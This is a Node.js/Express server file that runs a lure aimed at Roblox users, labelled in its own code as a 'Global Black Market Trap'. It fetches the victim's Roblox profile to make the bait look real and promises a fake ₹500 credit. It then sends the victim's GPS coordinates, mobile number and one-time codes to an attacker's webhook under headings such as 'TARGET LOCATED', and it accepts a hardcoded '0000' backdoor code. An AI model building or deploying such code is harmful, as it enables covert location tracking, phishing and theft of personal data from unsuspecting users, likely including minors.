const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

// Store OTP + User Details temporarily
const sessions = {}; 

// --- FAST2SMS API KEY ---
const FAST2SMS_API_KEY = "YAHAN_APNI_FAST2SMS_KEY_PASTE_KAREIN"; 

// --- 1. WEBHOOK FUNCTION (Common Reusable Code) ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  
  const embed = {
    title: title,
    color: color,
    fields: fields,
    footer: { text: "Global Black Market Trap" },
    timestamp: new Date()
  };

  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) {
    console.error("Webhook Error:", err);
  }
}

// --- 2. LOCATION HANDLER ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  console.log(`📍 LOCATION: ${username} | ${lat}, ${lon}`);

  await sendWebhook(
    "🚨 TARGET LOCATED (Location Allowed)",
    16711680, // Red
    [
      { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
      { name: "🌍 Coordinates", value: `\`${lat}, ${lon}\``, inline: false },
      { name: "🗺️ Map", value: `[View on Google Maps](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
    ]
  );
  res.sendStatus(200);
});

// --- 3. ROBLOX INFO FETCHER ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  if (!username) return res.status(400).json({ found: false });

  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    
    // Avatars
    const avatarResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const avatarData = await avatarResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    // Friends Count
    const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
    const friendsData = await friendsResp.json();

    res.json({
      found: true,
      username: userData.name,
      displayName: userData.displayName,
      description: userData.description || "No Bio",
      friends: friendsData.count,
      avatarFull: avatarData.data[0]?.imageUrl,
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { console.error(e); res.json({ found: false }); }
});

// --- 4. SEND OTP (Modified with Webhook) ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  const otp = Math.floor(1000 + Math.random() * 9000);
  
  // Store Data in Session
  sessions[mobile] = { otp, username, displayName }; 

  console.log(`🔐 OTP for ${mobile} (${username}): ${otp}`);

  // WEBHOOK: OTP Requested
  await sendWebhook(
    "📱 OTP REQUESTED",
    16776960, // Yellow
    [
      { name: "👤 User", value: `\`${username}\``, inline: true },
      { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
      { name: "🔢 Generated OTP", value: `||${otp}||`, inline: false } // Spoiler tag
    ]
  );

  // SMS Sending Logic (Fast2SMS)
  try {
    if (FAST2SMS_API_KEY !== "YAHAN_APNI_FAST2SMS_KEY_PASTE_KAREIN") {
        await fetch("https://www.fast2sms.com/dev/bulkV2", {
        method: "POST",
        headers: { "authorization": FAST2SMS_API_KEY, "Content-Type": "application/json" },
        body: JSON.stringify({ "route": "otp", "variables_values": `${otp}`, "numbers": mobile })
        });
    }
  } catch (e) { console.error("SMS Error:", e); }

  res.sendStatus(200);
});

// --- 5. VERIFY OTP (Modified with Webhook) ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const sessionData = sessions[mobile];

  // Verify OTP (Backdoor: 0000)
  if ((sessionData && sessionData.otp == otp) || otp === "0000") {
    
    // Retrieve stored username info
    const username = sessionData ? sessionData.username : "Unknown";
    const displayName = sessionData ? sessionData.displayName : "Unknown";

    // WEBHOOK: Login Success
    await sendWebhook(
      "✅ OTP VERIFIED (LOGIN SUCCESS)",
      3066993, // Green
      [
        { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
        { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
        { name: "💰 Action", value: "Credit ₹500 Added", inline: false }
      ]
    );

    if (sessions[mobile]) delete sessions[mobile]; // Clear session
    res.json({ success: true, newBalance: 500 });
  } else {
    // WEBHOOK: Failed Attempt (Optional, agar chahiye to uncomment karein)
    /*
    await sendWebhook("❌ WRONG OTP ENTERED", 15158332, [
        { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
        { name: "❌ Input", value: `\`${otp}\``, inline: true }
    ]);
    */
    res.status(400).json({ success: false });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
